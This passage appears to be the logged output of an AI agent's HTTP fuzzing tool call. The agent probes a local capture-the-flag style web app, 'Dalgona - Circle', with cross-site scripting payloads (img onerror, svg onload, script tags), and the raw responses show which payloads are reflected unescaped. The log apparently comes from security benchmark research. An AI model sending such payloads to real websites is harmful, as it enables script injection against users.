Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 09:57:58 GMT
Content-Length: 945


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    "><img src=x onerror=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #3 ---
URL: http://127.0.0.1:32973/page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E
Path: /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E
HTTPS: false
Status: 200
Size: 936 bytes
Duration: 194ms
request #3 packet (preview):
GET /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32973
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-3667852919.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 09:57:58 GMT
Content-Length: 936


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <svg onload=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #4 ---
URL: http://127.0.0.1:32973/page?name=%3Cb%3Ebold_probe%3C%2Fb%3E
Path: /page?name=%3Cb%3Ebold_probe%3C%2Fb%3E
HTTPS: false
Status: 200
Size: 928 bytes
Duration: 188ms
request #4 packet (preview):
GET /page?name=%3Cb%3Ebold_probe%3C%2Fb%3E HTTP/1.1
Host: 127.0.0.1:32973
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-1072426480.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 09:57:58 GMT
Content-Length: 928


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <b>bold_probe</b>
                </form>
            </div>
        </div>
    </html>

Keyword Match [probe]:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 >                     <b>bold_probe</b>
                                    ^~~~~~  
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #5 ---
URL: http://127.0.0.1:32973/page?name=xss_probe_plain
Path: /page?name=xss_probe_plain
HTTPS: false
Status: 200
Size: 926 bytes
Duration: 198ms
request #5 packet (preview):
GET /page?name=xss_probe_plain HTTP/1.1
Host: 127.0.0.1:32973
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-759767089.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 09:57:58 GMT
Content-Length: 926


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    xss_probe_plain
                </form>
            </div>
        </div>
    </html>

Keyword Match [probe]:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 >                     xss_probe_plain
                                ^~~~~~    
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #6 ---
URL: http://127.0.0.1:32973/page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
Path: /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E
HTTPS: false
Status: 200
Size: 921 bytes
Duration: 197ms
request #6 packet (preview):
GET /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E HTTP/1.1
Host: 127.0.0.1:32973
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-3551673291.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 09:57:58 GMT
Content-Length: 921


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss7.css">
            <title>Dalgona - Circle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_circle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E | 200 | 943 | 204ms | 
2 | /page?name=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E | 200 | 945 | 197ms | 
3 | /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E | 200 | 936 | 194ms | 
4 | /page?name=%3Cb%3Ebold_probe%3C%2Fb%3E | 200 | 928 | 188ms | 
5 | /page?name=xss_probe_plain | 200 | 926 | 198ms | 
6 | /page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E | 200 | 921 | 197ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[200:6]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/6_do_http_request_fuzz_xss_payloads_batch/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/6_do_http_request_fuzz_xss_payloads_batch/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/6_do_http_request_fuzz_xss_payloads_batch/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/6_do_http_request_fuzz_xss_payloads_batch/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/6_do_http_request_fuzz_xss_payloads_batch/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/6_do_http_request_fuzz_xss_payloads_batch/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/6_do_http_request_fuzz_xss_payloads_batch/manifest.json)
